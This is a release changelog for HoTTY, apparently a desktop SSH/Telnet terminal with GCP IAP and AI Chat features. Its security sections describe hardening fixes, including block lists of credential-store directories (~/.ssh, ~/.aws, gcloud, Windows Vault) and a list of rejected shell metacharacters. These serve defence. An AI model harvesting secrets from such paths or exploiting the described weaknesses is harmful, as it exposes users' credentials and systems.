- **New Session dialog: Hosts / GCP tabs now share a consistent layout.** Previously the **Hosts** tab visually shrank to 380 px (the tab bar sitting only above the host tree) while the **GCP** tab stretched to fill the modal — making the two tabs look like different widgets. The tab bar now spans the full modal width on both tabs, and on the **Hosts** tab the host tree, resize divider, and protocol form all live inside the tab body. The tab buttons themselves were also rebuilt as natural-width pills at the top-left of the strip (instead of two 50/50 half-width panes), so the protocol form on the right of the **Hosts** tab no longer reads as if it belonged to the **GCP** tab.
- **GCP Discovery: shorter "Compute Engine API not enabled" message.** The error that appears under a project row in the **GCP Instances** pane when the Compute Engine API is disabled (the typical case for `Default Gemini Project` / Vertex / AI-Studio-managed projects that never opted in to Compute Engine) was rewritten from two redundant sentences down to one. The duplicated project name and the "or enable it in the Cloud Console" alternative have been dropped; the remaining message keeps both the actionable `gcloud services enable compute.googleapis.com --project=…` command and the project ID, just less noisy in the pane.

## v2.0.3-beta2

A UX overhaul for Google Cloud IAP. IAP is no longer a per-host form field — the New Session dialog gains a dedicated **GCP** tab that browses every GCE instance across every project you have access to, with live status, start/stop controls, and a one-click connect. The connect path also now handles the "VM is stopped" case gracefully: HoTTY prompts before starting, or auto-starts when the host is configured to.

### Breaking Changes

- **Google Cloud IAP is no longer in the Protocol dropdown.** Both the **New Session** dialog and the host-tree add/edit modal drop the `Google Cloud IAP` protocol entry. Existing IAP entries in your saved host tree still connect on double-click (the IAP protocol itself, the `iapTunnel` shape, and the `gcloud-iap` connection path are unchanged on disk and at the backend), but they can no longer be created or edited through the host-tree form. To make a new IAP connection, open the **GCP** tab in the New Session dialog and double-click the VM you want.

### New Features

- **New GCP Instances tab in the New Session dialog.** A second tab next to **Hosts** lists every Google Compute Engine VM across every project you have access to, grouped by project, with live status glyphs (🟢 RUNNING, 🔴 stopped, 🟡 transitioning) and the last-refreshed timestamp. Selecting an instance highlights it; **double-clicking** an instance connects via IAP immediately. Each row has its own **Start** / **Stop** buttons — backed by `gcloud compute instances start` / `stop` — that show an optimistic "starting…" / "stopping…" label while polling `describe` for the real transition (PROVISIONING / STAGING / STOPPING) so the row reflects what GCP is actually doing. A top-of-pane **Refresh** action re-runs the full inventory: gcloud check, auth check, `projects list`, then `instances list --filter='zone:*'` per project. The pane streams progress (`gcloud → auth → projects → instances → done`) so a long refresh against many projects doesn't look hung.
- **Pre-connect VM auto-start prompt.** When you start an IAP connection — from the GCP tab, from a legacy saved IAP host entry, or from anywhere else — and the target VM is in `TERMINATED` or `SUSPENDED`, HoTTY now intercepts the connect before tunneling and either auto-starts the VM (when the saved host entry has `autoStart` set) or surfaces a modal asking whether to start it. The backend awaits the user's decision via a session-scoped one-shot and only proceeds with the IAP tunnel once the VM reaches `RUNNING`. Previously a connect to a stopped VM would hand off to `gcloud start-iap-tunnel`, hang briefly, and fail with an opaque tunnel error. One-shot connects from the new GCP tab default to auto-start (the user explicitly chose that VM, so prompting again would be churn).

## v2.0.3-beta1

A diagnostic-focused pre-release. The headline change instruments the Google Cloud IAP connection path end-to-end so when an IAP connect fails in a real environment, the debug log captures every phase boundary — gcloud and ssh.exe resolution, OS Login detection result, full subprocess argv and PIDs, gcloud stdout/stderr line-by-line, TCP-probe attempts, and elapsed times — instead of surfacing as an opaque "connection failed" string.

### Improvements

- **Google Cloud IAP connect now writes detailed phase-by-phase diagnostic logs.** Connecting via Google Cloud IAP now emits info-level logs at every step to the debug log file (open via the **Open Debug Log Folder** action). The log records the resolved `gcloud` program and `ssh.exe` paths, the presence of relevant environment variables (`PATH`, `APPDATA`, `USERPROFILE`, `CLOUDSDK_CONFIG`, …), the OS Login detection result and resolved username, the full `gcloud start-iap-tunnel` and `ssh.exe` argv, both subprocess PIDs, every line of `gcloud` stdout/stderr (previously debug-level and silently dropped in release builds), TCP-probe attempts against the picked local port, a heartbeat while waiting for tunnel-readiness, the captured `combined_log` if `gcloud` exits prematurely or readiness times out, and elapsed times for each phase. When an IAP connect fails, attaching this log file to a bug report is now enough to triangulate the cause (auth / network / OS Login / SSH key) without further reproduction.

## v2.0.2

A maintenance release. The headline change is a fix to the Google Cloud IAP tunnel readiness detection that caused fresh IAP connections to retry several times before succeeding. Two security follow-ups close renderer-side bypass gaps in the file-drop and ping-monitor flows — both no-known-exploit, but they were quietly eating into the dialog-attestation pattern used elsewhere in the app — and a small theming and UI consistency pass rounds out the release.

### Improvements

- **Hidden AI tab gradient is now themeable end-to-end.** Added a new `--color-danger-shade` theme variable (a darker variant of `--color-danger`) for the gradient endpoints on hidden AI chat tabs. Previously the endpoints mixed toward a hardcoded `black`, which looked right on dark themes but didn't reverse on light. Custom themes can now tune the shade alongside the other danger colors via **Settings &rarr; Appearance &rarr; Create Custom Theme &rarr; Status & Signals**.
- **Text Editor pane button consistency.** The Text Editor menu button and find-bar button now follow the standard `:hover:not(:disabled)` pattern (matching the Log Viewer and Ping Monitor toolbar buttons), and the find-bar button drops a stray border so it visually matches the menu button in the same pane.

### Bug Fixes

- **gcloud IAP tunnel readiness detection no longer trips on Python stderr buffering.** Connecting via Google Cloud IAP would silently fail readiness detection because `gcloud`'s `tunnel-through-iap` subprocess block-buffers its stderr when piped, so the "Listening on port N" line never reached HoTTY in time and the connect retried. Detection is now a TCP probe against the chosen local port rather than a stderr text scan, and the redundant pre-connect probe is removed.

### Security

- **Text Editor file-drop now requires explicit user attestation.** When the renderer asks the backend to approve a file path that was dragged into the Text Editor, the backend now shows a native OS confirm dialog before adding the path to the approved set. The previous flow accepted any non-symlink, non-sensitive, &le;50 MB path that the renderer supplied, which left a renderer-side bypass of the dialog-attestation pattern already used by `text_editor_open_file` / `text_editor_save_file`. Approvals are cached per-session so re-opening the same file in the same launch does not re-prompt; a fresh app launch prompts again. The Tauri-level drag-and-drop event is still disabled, so the prompt cannot be triggered without a renderer-initiated request.
- **Ping Monitor CSV logging now requires a user-approved log directory.** When CSV logging is enabled on a ping monitor, the backend now consults `LogManager::is_dir_approved` before writing the file — matching the gating already in place for session logging. If the directory has not been approved via the **Browse...** picker or the native confirm dialog, the monitor still runs but does not produce a CSV (and does not emit a fake log-file path back to the renderer). Use the **Browse...** button on the Ping Monitor pane to approve the directory once; the approval persists alongside the existing session-log approvals.

## v2.0.1

A focused follow-up to v2.0.0. The headline change makes **Google Cloud IAP** a top-level protocol so IAP connections no longer require any SSH credentials. The rest is security — two file-system protections that close a renderer-side enumeration gap and repair a Windows-only matcher bug that had been silently disabling the existing sensitive-path checks — plus a small UI-font consistency pass left over from the v2.0.0 polish round.

### New Features

- **Google Cloud IAP is now a first-class protocol.** Previously a "Connect via Google Cloud IAP" checkbox inside the SSH form, IAP is now its own entry in the Protocol dropdown (in both the New Session dialog and the host-tree add/edit modal). When you select it, the username / password / private-key fields disappear entirely — HoTTY delegates the connection to <code>gcloud compute ssh --tunnel-through-iap</code>, which handles the IAP tunnel, OS Login mapping, automatic SSH key generation (<code>~/.ssh/google_compute_engine</code>), key registration with the project, and authentication on your behalf. You only need a Google Cloud SDK install and a completed `gcloud auth login`. The host tree shows IAP entries as `<project>:<instance> (IAP)` so they're easy to recognise.

### Improvements

- **UI font consistency.** Action buttons in the **Confirm**, **Paste Confirmation**, **SSH Host Key**, **Ask AI**, and **Custom Theme Creator** modals, plus toolbar buttons in the **Log Viewer**, **Ping Monitor**, and **Text Editor** panes, now use the UI chrome font (`--ui-font-family`). Several were rendering in the monospace `--font-family`, which looked subtly off against the surrounding chrome. Inner monospace content (paste preview, host-key fingerprint, etc.) is unchanged. The Confirm, Ask AI, and Custom Theme Creator modal containers also pick up an explicit chrome-font declaration that was missing.

### Security

- **File Explorer refuses to list sensitive directories.** The file-browser pane (and the underlying `file_explorer_list_directory` Tauri command) now refuses to enumerate paths that resolve under credential-store directories — `~/.ssh`, `~/.aws`, `~/.azure`, `~/.gnupg`, `%APPDATA%\Roaming\gcloud`, `%APPDATA%\Local\Microsoft\Vault`, HoTTY's own `%APPDATA%\{Roaming,Local}\com.hotty.terminal`, and the rest of the existing block-list. Previously the renderer could enumerate any directory; while contents were not exposed, filenames and mtimes leaked which credentials existed and when they were last touched. This is defence-in-depth — exploitation required a renderer compromise to begin with — but the Text Editor and Log Viewer read paths were already gated this way, and the File Explorer should match.
- **Sensitive-path matcher repaired on Windows.** `is_sensitive_path()` — the gate behind the Text Editor read/write, dropped-file approval, and Vertex AI service-account key file flows — compared canonical paths via a `starts_with(home + dir)` prefix check. On Windows, `canonicalize()` returns paths with a `\\?\` verbatim prefix, which the matcher did not strip, so the comparison never matched and the gate was effectively a no-op on canonical paths. The matcher now strips the verbatim prefix from both the resolved path and the home directory before comparing, and a regression test covers it. No exploitation has been reported, but the on-disk protection these flows were nominally enforcing now actually fires.

## v2.0.0

The v2.0.0 stable release. A final hardening pass lands five additional defence-in-depth measures around credential storage and the Tauri command surface, plus minor visual cleanup across the modal family.

### Improvements

- **Modal consistency polish.** Several minor visual inconsistencies were aligned across the modal family: **Ask AI** now clips its content cleanly to the rounded corners while scrolling, the **System Prompt** overlay no longer adds an extra inset, the **Custom Theme Creator** dialog uses the standard modal z-index, and the **Paste Confirmation** and **SSH Host Key** dialogs use the chrome font for their containers (inner monospace previews and fingerprints unchanged). The Text Editor menu, find-bar, and find-close buttons now use the standard 4px corner radius.

### Security

- **AI service-account key files require dialog attestation.** Vertex AI's `service_account` auth path now refuses any `keyFilePath` that was not picked through the native file dialog. A compromised renderer can no longer point AI authentication at an arbitrary on-disk JSON key. The `auto_auth` resume path is unaffected — it loads `client_email` and `private_key` from the DPAPI-encrypted on-disk config and never re-reads the user's key file.
- **DPAPI ciphertexts are now bound to HoTTY.** New credentials are encrypted with `CryptProtectData` using HoTTY-specific entropy plus an internal "HoTTY" marker prepended to the plaintext. The renderer-callable `dpapi_decrypt` / `dpapi_decrypt_batch` commands therefore refuse foreign DPAPI blobs (e.g. another application's encrypted-key blob), where they previously functioned as a generic per-user decrypt oracle. Pre-entropy `[SAFE]` blobs from earlier HoTTY versions still decrypt transparently and upgrade in place on the next save.
- **Sensitive-path block list extended.** The Text Editor and dropped-file approval flow now refuse paths under `~/.aws`, `~/.azure`, `%APPDATA%\Roaming\gcloud`, `%APPDATA%\Local\Microsoft\Vault`, `~/.config/gcloud`, and HoTTY's own `%APPDATA%\{Roaming,Local}\com.hotty.terminal` directories. The last entry matters: it prevents a write-via-editor path from tampering with HoTTY's `approved_log_dirs.json`, `vertexai_config.json`, etc., which would otherwise undermine the dialog-attestation invariants used elsewhere in the app.
- **Telnet auto-login no longer leaks the password as the username.** A telnet server whose pre-login banner ended in `...Password:` (instead of the expected `Username:`) used to make the auto-login state machine fall straight through to the password phase before sending the username — causing the configured password to be sent into the username field. The state machine now reacts only to a real username prompt while waiting for the username.
- **Backend session config debug output redacts credentials.** `SshConfig`, `TelnetConfig`, and `JumpboxConfig` no longer expose `password` / `private_key_passphrase` values through Rust's `{:?}` debug formatter. They were not reaching any log call site today; this is defence-in-depth against a future log-format regression accidentally dumping them.

## v2.0.0-beta13

A second hardening pass before the stable release. Terminal font and scrollback settings now apply to already-open sessions, AI Chat tabs follow their linked terminal through close events, and three security mitigations land around frontend logging, log-folder access, and external URL opening.

### Improvements

- **Terminal font and scrollback updates apply to open sessions.** Changing **Settings &rarr; Appearance &rarr; Font Size**, **Font Family**, or **Settings &rarr; General &rarr; Scrollback Buffer** now retunes already-running terminals immediately. Previously the new values only took effect for new connections.
- **AI Chat tabs follow session lifecycle.** When a terminal session closes (auto-close on disconnect or manual close), tabs in any AI Chat pane that were linked to that session are closed too. The last tab in a pane is unlinked instead of closed so the pane keeps a usable tab.
- **Modal close-X buttons unified.** The header close-X font size in **Ask AI** and **System Prompt** dialogs now matches the rest of the modal family.

### Security

- **Log folders require explicit approval.** Logging only writes to — and Log Viewer only reads from — folders that the user has approved. Picking a folder via the **Browse...** button approves it automatically; a typed path triggers a native OS confirm dialog the first time it is used. Approvals are persisted to `%APPDATA%\com.hotty.terminal\approved_log_dirs.json` (per-user, renderer cannot write to it), so the dialog only appears once per folder ever — not on every app launch. A compromised renderer cannot synthesise that approval, so it cannot point logging or the Log Viewer at attacker-supplied paths just by calling Tauri commands.
- **External URLs outside a curated allowlist now require user confirmation.** Links to the HoTTY repository, gcloud install docs, the GPL license, and the Google OAuth consent flow continue to open immediately. Any other URL — including links the user clicks in terminal output or AI chat — opens a native confirm dialog showing the full URL before it is handed to the system browser. The Tauri capability scope is correspondingly narrowed so only the curated hosts are reachable through the plugin.
- **Frontend log forwarding redacts credential-like fields.** Calls to `logDebug` (the channel that forwards messages from the renderer to the persisted debug log under `%APPDATA%/com.hotty.terminal/logs/`) now strip values for fields named `password`, `apikey` / `api_key` / `api-key`, `secret`, `token`, `clientSecret`, `privateKey`, `refreshToken`, `accessToken`, plus `Bearer` HTTP headers. Messages are also capped at 4 KB on both ends. This is defence-in-depth: it does not fix a known leak in current code, it limits the blast radius of any future regression that accidentally logs a credential.

## v2.0.0-beta12

A hardening pass before the stable release. Modernised SSH algorithm defaults, a stream-idle watchdog for AI Chat, fixes for several quiet data-integrity bugs (host tree, AI chat history, persona settings), and a sweep of UX polish around modals, focus, and validation.

### New Features

- **AI Chat tab → linked terminal flash** — clicking an AI Chat tab whose conversation is linked to a terminal session briefly highlights that terminal pane so you can tell at a glance which session it belongs to.
- **AI stream idle watchdog** — if an AI provider stops sending data mid-response (network drop, hung backend, etc.), the in-flight request is cancelled after 3 minutes of silence and the chat shows an error instead of staying stuck on "streaming".
- **`diffie-hellman-group-exchange-sha1` confirmation prompt** — enabling this deprecated KEX in **Settings → Protocols → SSH Algorithms** now shows a warning dialog explaining that SHA-1 is broken and offering safer alternatives.
- **OS-locale-aware AI Chat language** — first-run users on Japanese-locale machines now see the AI Chat language set to 日本語 by default instead of English. Existing users keep whatever they had selected.
- **SessionDialog input validation** — the connection form now catches empty hosts, ports outside 1–65535, malformed GCP project IDs, and CRLF/whitespace injection before the connect is attempted.

### Improvements

- **Modern SSH KEX defaults** — `diffie-hellman-group14-sha256` ships enabled and `diffie-hellman-group1-sha1` ships disabled in the bundled algorithm list. Existing users keep their saved choices; algorithms newly added in a release are merged into the user's saved file on load so security improvements aren't blocked behind a manual reset.
- **Jumpbox host-key prompt now times out** — leaving the bastion's host-key prompt unanswered used to hang the whole connect indefinitely. The prompt now disconnects after 5 minutes if no response.
- **Modal Escape stack** — pressing Escape with multiple modals open now only closes the topmost one. Previously every mounted modal's listener fired in parallel and could close background dialogs you didn't see.
- **Focus is restored after a modal closes** — closing a modal returns focus to whatever element had it before the modal opened (input field, terminal, button) instead of leaving focus stranded on a removed button.
- **Multi-byte prompt detection** — terminal text is now NFC-normalised before matching against your prompt-pattern regex, so prompts containing combining marks or full-width characters (Japanese, accented Latin) are detected consistently regardless of how the device sent them.
- **Surfaced silent failures** — clipboard copy and session-logging toggle failures now show as toast notifications instead of being swallowed, and AI Chat surfaces invoke errors that previously left the UI stuck in a "streaming" state.
- **Faster failure on unreachable AI providers** — AI HTTP requests now have a 30-second connect timeout so misconfigured endpoints fail quickly rather than hanging the chat.

### Bug Fixes

- **Session disconnect was leaking background tasks.** SSH/Serial/WSL/Local sessions used `tokio::time::timeout` on the reader/writer/keepalive task handles, but timing out only dropped the JoinHandle (detached the task) instead of aborting it. Long-lived runs slowly accumulated zombie tasks. The grace period is now 1.5 seconds and overruns are explicitly aborted.
- **AI Chat could break after cancelling a response.** Cancelling a stream left the user message in chat history without an assistant reply, violating the user/assistant alternation Anthropic requires. The next request would be rejected by the API. Cancelled turns now record an `[cancelled]` placeholder so subsequent messages send cleanly.
- **`aiCommandIdleTimeoutSecs`, custom AI personas, and other settings could be wiped on upgrade.** The settings migration unconditionally overwrote `aiPersonas` with the bundled defaults at version bumps. Customised prompts and user-added personas are now preserved across upgrades; use **Reset All Personas** in Settings to pull in the latest stock prompts on demand.
- **Update notifier got the order of `beta9` vs `beta10` wrong.** Lexicographic string compare ranked `beta10 < beta9`, so users on `beta10` could be told a `beta9` was newer (or no update was offered). Pre-release tags are now compared numerically when they share the same alphabetic prefix.
- **Host tree edits could be lost under rapid edits.** Encryption is asynchronous, and two quick edits could complete out of order — the older encryption result would overwrite the newer one in `localStorage`. Writes are now guarded by a monotonic counter so only the most recent encryption is persisted.
- **Session status briefly flickered through duplicate error transitions.** Both the connect-promise catch block and the `onSessionError` listener pushed a state update + log entry for the same failure. The redundant path is now suppressed.
- **Re-opening Settings could show a stale "enable SHA-1?" warning dialog.** If the user closed the Settings modal while the confirmation prompt was up, the pending state survived and the dialog reappeared on the next open. The state now resets on tab unmount.
- **Closing an AI Chat pane before its linked terminal leaked watch buffers.** The buffer for the linked session lingered until the session itself was removed. Session removal now always evicts its buffer regardless of which pane was watching.

### Security

- **Text Editor refuses to approve dropped symlinks.** Dragging a file into the Text Editor now rejects symbolic links directly so a user can't be tricked into approving a link that resolves to a sensitive location.
- **`known_hosts` write failures are now visible to the user.** When SSH cannot save or remove an entry (permission denied, disk full, etc.) the failure is logged and an `ssh-known-hosts-warning` event is emitted so you find out at the time, not on the next connection where the host key prompt reappears unexpectedly.
- **DPAPI passthrough now warns on suspicious input.** When the credential decryptor falls back to plaintext passthrough on input that *looks* prefixed (starts with `[` but with an unknown tag), it now logs a warning so accidental corruption of the encryption tag is visible in logs.

## v2.0.0-beta11

A correctness and security release. The SSH algorithm preferences in Settings now actually drive the handshake (they were previously cosmetic), unblocking legacy devices that need SHA-1 KEX, 3DES, or DSA host keys, and the jumpbox SSH path picks up the same `known_hosts` I/O hardening already applied to the direct path.

### Bug Fixes

- **SSH algorithm preferences from Settings now apply to connections.** Previously the kex / cipher / MAC / host-key toggles in **Settings &rarr; Protocols &rarr; SSH Algorithms** were saved but never read by the SSH client — every session offered russh's hardcoded default list regardless of what was selected in the UI. They now drive the handshake for both direct SSH and jumpbox connections. This unblocks legacy devices (e.g. Cisco Catalyst 3650, older Cisco IOS) that require SHA-1 KEX (`diffie-hellman-group14-sha1`, `diffie-hellman-group1-sha1`, `diffie-hellman-group-exchange-sha1`), `3des-cbc`, or `ssh-dss` host keys — these are now selectable and effective.
- Disabling every algorithm in a category now fails the connection with a clear error rather than silently falling back to library defaults. Unknown algorithm names in the saved config log a warning and are skipped instead of being silently ignored.

### Security

- **Jumpbox known_hosts I/O errors now refuse the connection** instead of treating the host as new. Matches the existing hardening on the direct SSH path; prevents an attacker who can corrupt or chmod-zero the bastion's `known_hosts` from coaxing the user back into a "new host" prompt and accepting an attacker-controlled key.

## v2.0.0-beta10

A major AI Chat UX overhaul: per-pane tabs with smart linking to terminal sessions, an inline execution mode bar with pause/resume, a new device-response idle timeout, and a tightened Network Expert persona prompt.

### New Features

- **AI Chat tabs** — AI Chat panes now host multiple tabs in a top-of-pane tab strip. Toggling **AI Monitor** on a terminal links a tab to that session; turning it on for additional terminals creates a new tab per terminal so concurrent watch streams stay separated. Selecting a terminal mirrors the active AI tab back to the matching link, and the currently linked terminal is shown as a chip next to the input. Use **+ New chat** to start a fresh tab.
- **Inline execution mode bar with pause/resume** — the AI Chat pane now has an Execution Mode chip docked at the bottom of the input card with a dedicated pause/resume control for the auto-run loop. The same controls used to live behind a Settings dialog.
- **AI command idle timeout** — new `aiCommandIdleTimeoutSecs` setting (default 10 seconds, `0` disables, 30-minute hard cap) replaces the previous silent 30-second wall-clock timeout in the AI execute polling loop. When the timeout fires, the captured output and a `[no response from device for N seconds]` note are sent to the AI so the conversation continues instead of stalling.

### Improvements

- **AI Chat UX redesign** — chip-style mode picker, linked-terminal chip, empty-state onboarding, send-disabled hints, and live streaming-token feedback.
- **Unified AI Chat input** — input, attachments, and the execution-mode chip are now part of a single rounded card with the chip right-aligned for a cleaner footprint.
- **AI Chat header settings popover** — settings previously scattered across the AI Chat header are consolidated into a popover triggered from the input toolbar; the standalone System Prompt button is removed and now lives inside the popover.
- **Collapsible terminal output blocks** — terminal output captured into AI Chat messages renders as a collapsible block with the first command line, line count, and character count visible in the header. Click or press <kbd>Enter</kbd>/<kbd>Space</kbd> to expand.
- **Network Expert persona prompt** — rewritten with a leading mandatory start-of-session protocol (REPLY 1: show-version equivalent, REPLY 2: terminal-length-0 equivalent, REPLY 3+: address user) so paginated devices no longer stall the AI response loop.
- **SSH/Telnet connect timeout default** — bumped from 3 seconds to 5 seconds, more forgiving to slower jumpbox / IAP-tunnel paths.

### Bug Fixes

- **AI Chat target chip stuck** — the linked-terminal chip now clears when its session is removed or **AI Monitor** is turned off, instead of staying displayed against a non-existent session.
- **AI execute output truncation** — fixed a path where long terminal output captured for the AI execute loop was truncated before reaching the model.

## v2.0.0-beta9

Automatic v1→v2 host-tree credential migration, paste-flow fixes, and security hardening around the asset protocol and SSH known-hosts handling.

### Improvements

- **Automatic v1→v2 host-tree credential migration** — host trees imported or carried over from the previous Electron build of HoTTY (v1) used `[SAFE]` + base64(`v10` + DPAPI blob) for `username` / `password`. On first load, those entries are now upgraded in place to the v2 format (`[SAFE]` + base64(DPAPI blob)). The migration runs in the Rust backend, is idempotent (v2 entries pass through byte-for-byte), and plaintext credentials never cross the IPC boundary.

### Bug Fixes

- **Ctrl+V pasted clipboard content twice** — pressing Ctrl+V used to insert the clipboard content once before the paste-confirmation dialog opened, and again when the user clicked "Paste". xterm.js's internal `paste` DOM listener was firing independently of our keydown interceptor. The terminal host now suppresses the native paste event so the confirmation dialog is the sole paste path. Right-click paste was unaffected.
- **Terminal lost focus after the paste-confirmation dialog closed** — confirming or cancelling the paste dialog left focus stranded on the (now-removed) Paste button, requiring an extra click before the keyboard worked again. Focus is now restored to the originating terminal pane after the dialog unmounts.

### Security

- **Tighter Tauri asset protocol scope** — the `assetProtocol.scope` in `tauri.conf.json` was widened to `**` (any path) earlier in the v2 line. It is now restricted to image extensions only (`.png`, `.jpg`, `.jpeg`, `.gif`, `.bmp`, `.webp`, `.ico`, `.svg`). The pane-background-image feature continues to work; defense-in-depth against renderer compromise.
- **SSH refuses connection on known_hosts I/O errors** — previously, *any* error reading `known_hosts` (permission denied, disk failure, partial read) was silently treated as "this is a new host" and the user was re-prompted. An attacker who could corrupt or chmod-zero the file could exploit this to coax the user into accepting a substituted host key for an already-trusted host. Real I/O errors now log and refuse the connection; "file not found" still correctly returns the new-host prompt for first-time users.

## v2.0.0-beta8

Connection lifecycle UI, horizontal scrolling for unwrapped lines, and a rebuilt terminal layout that keeps the marker and scrollbar pinned to the right edge.

### New Features

- **Connection lifecycle overlay** — sessions now show a Connecting overlay while the transport is being established, and surface failures via dismissible toast notifications instead of failing silently. Session status gains explicit `connecting` and `error` values, with dedicated theme colors for the tab and pane border.
- **Configurable connect timeout** — SSH and Telnet connections now time out after a user-configurable interval (default 3s) instead of hanging indefinitely.
- **Horizontal scrolling when Line Wrap is off** — disabling Line Wrap re-enables a horizontal scrollbar on terminal panes that grows as the cursor advances past the right edge. Pressing Enter snaps the scroll back to column 0, and the host auto-scrolls to keep the cursor in view as you type.

### Improvements

- **Three-rail terminal layout** — the prompt marker indicator and the vertical scrollbar are now rendered in dedicated DOM rails outside the xterm host. They stay anchored to the pane's right edge regardless of the host's horizontal scroll position, so scrollbar, marker, and text never overlap.
- **Custom vertical scrollbar in terminals** — replaces xterm v6's default Monaco-style scrollbar with one that matches the rest of the app's chrome (driven by the global scrollbar styles).
- **Connecting-state theme colors** — added matching defaults across Dark, Medium, and Light themes for the new connecting tab/pane state.

### Bug Fixes

- **Prompt marker color** — prompts now correctly use the prompt-default theme color (red), with the prompt-active color (blue) reserved for non-prompt content.
- **Prompt marker detection** — replaced a stale buffer-position reference that caused intermittent detection misses, and trailing unused rows no longer carry markers.
- **Prompt marker positioning** — markers are now anchored to the right edge directly, so positioning no longer drifts with the parent's left edge or horizontal scroll. Includes a CSS fallback for overlay scrollbars and a content-based check that survives cursor transitions during startup.
- **Scrollbar corner artifacts** — hides the bottom-right scrollbar corner / resizer / button artifacts that previously appeared in some panes.
- **Terminal viewport could rewind on output** — in the three-rail layout introduced in this release, fast terminal output (e.g. `dir` listings) could leave the viewport one line behind, hiding the latest prompt until the next keypress forced a re-scroll. The custom scrollbar rail now updates its spacer geometry synchronously with terminal scroll events, so the viewport stays aligned with the newest output.

## v2.0.0-beta7

Safer in-place upgrades, a dependency security update, and modal stacking fixes.

### Bug Fixes

- **Installer no longer defaults to "Uninstall before installing" on upgrade** — when the installer detects an existing HoTTY installation, the **"Don't uninstall (keep settings)"** radio is now pre-selected and focused for upgrade and downgrade scenarios. Previously the destructive "Uninstall" option was the default, and clicking through could wipe the HostTree and AI provider credentials stored in WebView2 local storage. Same-version reinstall behavior is unchanged.
- **Help modal z-index** — corrected from `10001` to `10000` so it follows the base-modal convention; the previous value risked layering above unrelated nested overlays.
- **Save-confirm modal z-index** — corrected from `10001` to `10000` for the same reason; this dialog is never shown over another modal.

### Security

- **DOMPurify upgraded to 3.4.0** — addresses [GHSA-39q2-94rc-95cp](https://github.com/advisories/GHSA-39q2-94rc-95cp), where `ADD_TAGS` short-circuit evaluation could bypass `FORBID_TAGS`. AI-rendered markdown is sanitized through DOMPurify, so this hardens that surface.

## v2.0.0-beta6

Sixth beta release, focused on UI polish, futuristic theming effects, customizable empty-pane backgrounds, and continued security hardening.

### New Features

- **Unused pane background** — in **Settings → Appearance**, choose a solid color or custom image to display in empty grid panes
- **Futuristic theme effects** — new **Futuristic Effects** section in the Custom Theme Creator: neon glow on active panes and sidebar icons, glassmorphism backdrop blur on modals, and configurable icon stroke width / glow blur
- **File Explorer sidebar preference** — File Explorer now opens into an empty sidebar slot by default (new `preferSidebar` pane allocation strategy) instead of filling a grid cell
- **Empty pane drop hints** — empty grid cells display their pane number and a "Drop Tab Here" hint to guide tab placement

### Improvements

- **Settings UI redesign** — Appearance, Features, General, and Protocols tabs reorganized into grouped "cards" with section titles (Layout, Theme, Font, Terminal Display) for easier scanning
- **Theme refresh** — brighter `accent-color` (`#00b4ff` in dark) plus new `prompt-highlight-default`, `glow-*`, and `glass-*` theme variables across Dark, Light, and Medium themes
- **Lighter-weight icons** — SVG stroke width reduced from `2` to `1.5` across AI Chat, File Explorer, Log Viewer, Ping Monitor, Help, App Sidebar, Tab Bar, and Sidebar for a more refined look
- **Backdrop blur on modals** — subtle 6px blur behind all modal overlays
- **Prompt highlight default tracks theme** — when unset, the terminal prompt highlight color falls back to `--prompt-highlight-default` so it follows the current theme
- **Ask AI modal styling** — restored primary-button background, padding, and hover state that had regressed
- **Dependency cleanup** — removed unused `@tauri-apps/plugin-shell` npm dependency

### Bug Fixes

- **v1 htree import no longer corrupts credentials** — fixed field-mapping bug where imported usernames and passwords from legacy v1 host trees were mangled
- **About tab GitHub link** corrected and repository URL updated to `horryworks/HoTTY-Rust-Tauri`
- **Duplicate session race** — `connect_session` now re-checks for duplicate session IDs after connect completes and safely disconnects the new service on collision

### Security

- **Text Editor TOCTOU hardening** — `text_editor_read_file` / `write_file` re-validate the resolved path and file size at I/O time, guarding against symlink swaps after the dialog approval
- **Log Viewer TOCTOU fix** — `read_log_file` reads from the re-canonicalized path rather than the originally resolved path
- **HTML sanitizer tightened** — DOMPurify now forbids `svg`, `iframe`, `object`, `embed`, `script`, `link`, `base` tags and a broad set of `on*` event-handler attributes in AI-rendered markdown
- **WSL distribution name validation** — rejects shell metacharacters (`$`, backtick, `;`, `&`, `|`, redirects, quotes, whitespace) before the regex check as defense-in-depth
- **GCP IAP tunnel argv hardening** — gcloud invocations pass arguments as an argv array on Windows (`cmd /C gcloud.cmd <args>`) instead of a manually-escaped shell string, eliminating quoting-based injection risk
- **Asset protocol scoping** — enabled Tauri `protocol-asset` with an explicit CSP `img-src` allowance for `http://asset.localhost` so user-selected pane background images can be served safely

## v2.0.0-beta5

Fifth beta release, focused on security hardening, themeable AI provider branding, and UI polish.

### Improvements

- **Themeable AI provider icons** — the Gemini gradient, OpenAI, Anthropic, and Vertex AI icon colors are now driven by theme variables (`provider-gemini-1/2/3`, `provider-openai`, `provider-anthropic`, `provider-vertex-ai`) and exposed as a new **AI Providers** section in the Custom Theme Creator
- **Shell plugin replaced with opener** — migrated from `tauri-plugin-shell` to the lighter-weight `tauri-plugin-opener` for external URL handling, reducing the allowed capability surface
- **AI provider streaming cleanup** — Anthropic, Gemini, OpenAI, and Vertex AI providers now emit the chat-done event on cancellation/empty responses, avoiding orphaned loading states
- **Modal consistency** — standardized action-button padding (`6px 16px`) and footer gap (`8px`) across ConfirmModal, PasteConfirmationModal, and AskAiModal per the UI conventions

### Security

- **SSH credential zeroization on auth failure** — passwords and key passphrases are now wiped from memory immediately after the authentication attempt, whether it succeeds or fails, closing a window where plaintext secrets could linger on failed login
- **IAP tunnel zone filter hardening** — GCE instance listing now passes the zone via the dedicated `--zones=` flag rather than a `--filter=zone:(…)` expression, eliminating exposure to gcloud filter-syntax edge cases
- **DPAPI unsafe-block documentation** — added explicit SAFETY invariants to both `CryptProtectData` / `CryptUnprotectData` call sites covering buffer initialization, lifetime, and `LocalFree` ownership

## v2.0.0-beta4

Fourth beta release, focused on jumpbox tunneling, auto-update notifications, safer editing workflows, and security hardening.

### New Features

- **SSH/Telnet Jumpbox (bastion) tunneling** — connect through an SSH bastion host to a target SSH or Telnet server via `direct-tcpip` channel forwarding, with its own host-key verification and keyboard-interactive auth
- **Auto-update notification** — on startup, checks the GitHub releases API for a newer version and shows a dismissible notification linking to the release page
- **Unsaved changes prompt** — Text Editor now shows a Save / Discard / Cancel modal when closing a tab or quitting with unsaved edits, backed by a dirty-editor tracker shared across panes
- **AI System Prompt viewer** — inspect the effective system instruction sent to the current AI persona, with copy-to-clipboard support
- **React Error Boundary** — top-level error boundary catches renderer crashes and shows a recoverable fallback instead of a blank window

### Improvements

- **Telnet service** — refactored connection path to share the jumbox tunnel abstraction with SSH, unifying transport handling
